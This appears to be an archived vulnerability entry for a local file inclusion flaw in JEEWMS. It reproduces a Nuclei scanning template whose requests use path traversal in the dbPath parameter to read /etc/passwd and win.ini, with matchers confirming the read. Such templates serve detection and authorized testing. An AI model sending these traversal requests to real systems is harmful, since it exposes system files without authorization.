---
title: 'jeewms-lfi: JEEWMS - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: jeewms
product: JEEWMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jeewms-lfi.yaml
biupoc_url: https://poc.biu.life/ti/YJzGws6tqf8ZDJHePXNuwmE9ZxprFTqpqaFsm3xd9UjFKvRSJvthvGrUZDjN1vPk86P2i0kYkpKmpOURmiEPBSM
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jeewms-lfi.yaml
- https://s4e.io/tools/jeewms-local-file-inclusion
- https://app.opencve.io/cve/?vendor=huayi-tec&product=jeewms
- https://gitee.com/erzhongxmu/JEEWMS/issues/IC5FNV
- https://mp.weixin.qq.com/s/ylOuWc8elD2EtM-1LiJp9g
---

# jeewms-lfi: JEEWMS - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YJzGws6tqf8ZDJHePXNuwmE9ZxprFTqpqaFsm3xd9UjFKvRSJvthvGrUZDjN1vPk86P2i0kYkpKmpOURmiEPBSM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JEEWMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JEEWMS is vulnerable to local file inclusion.

## PoC

```yaml
id: jeewms-lfi

info:
  name: JEEWMS - Local File Inclusion
  author: pikpikcu
  severity: high
  description: JEEWMS is vulnerable to local file inclusion.
  reference:
    - https://mp.weixin.qq.com/s/ylOuWc8elD2EtM-1LiJp9g
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: jeewms,lfi,vuln

http:
  - raw:
      - | #linux
        GET /systemController/showOrDownByurl.do?down=&dbPath=../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
      - | #windows
        GET /systemController/showOrDownByurl.do?down=&dbPath=../Windows/win.ini HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "\\[(font|extension|file)s\\]"
        condition: or
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210080bce89246cba99d739c89a24c75e86215aac59121bca7adefdbe6d045b5af740221009c23bcd613d45a2a565a85b5d82cd7b48ac90576c949819962eb8927bb8006c0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jeewms-lfi-jeewms-local-file-inclusion.yaml`](../../pocs/2025/2025_jeewms-lfi-jeewms-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jeewms-lfi.yaml
- https://s4e.io/tools/jeewms-local-file-inclusion
- https://app.opencve.io/cve/?vendor=huayi-tec&product=jeewms
- https://gitee.com/erzhongxmu/JEEWMS/issues/IC5FNV
- https://mp.weixin.qq.com/s/ylOuWc8elD2EtM-1LiJp9g
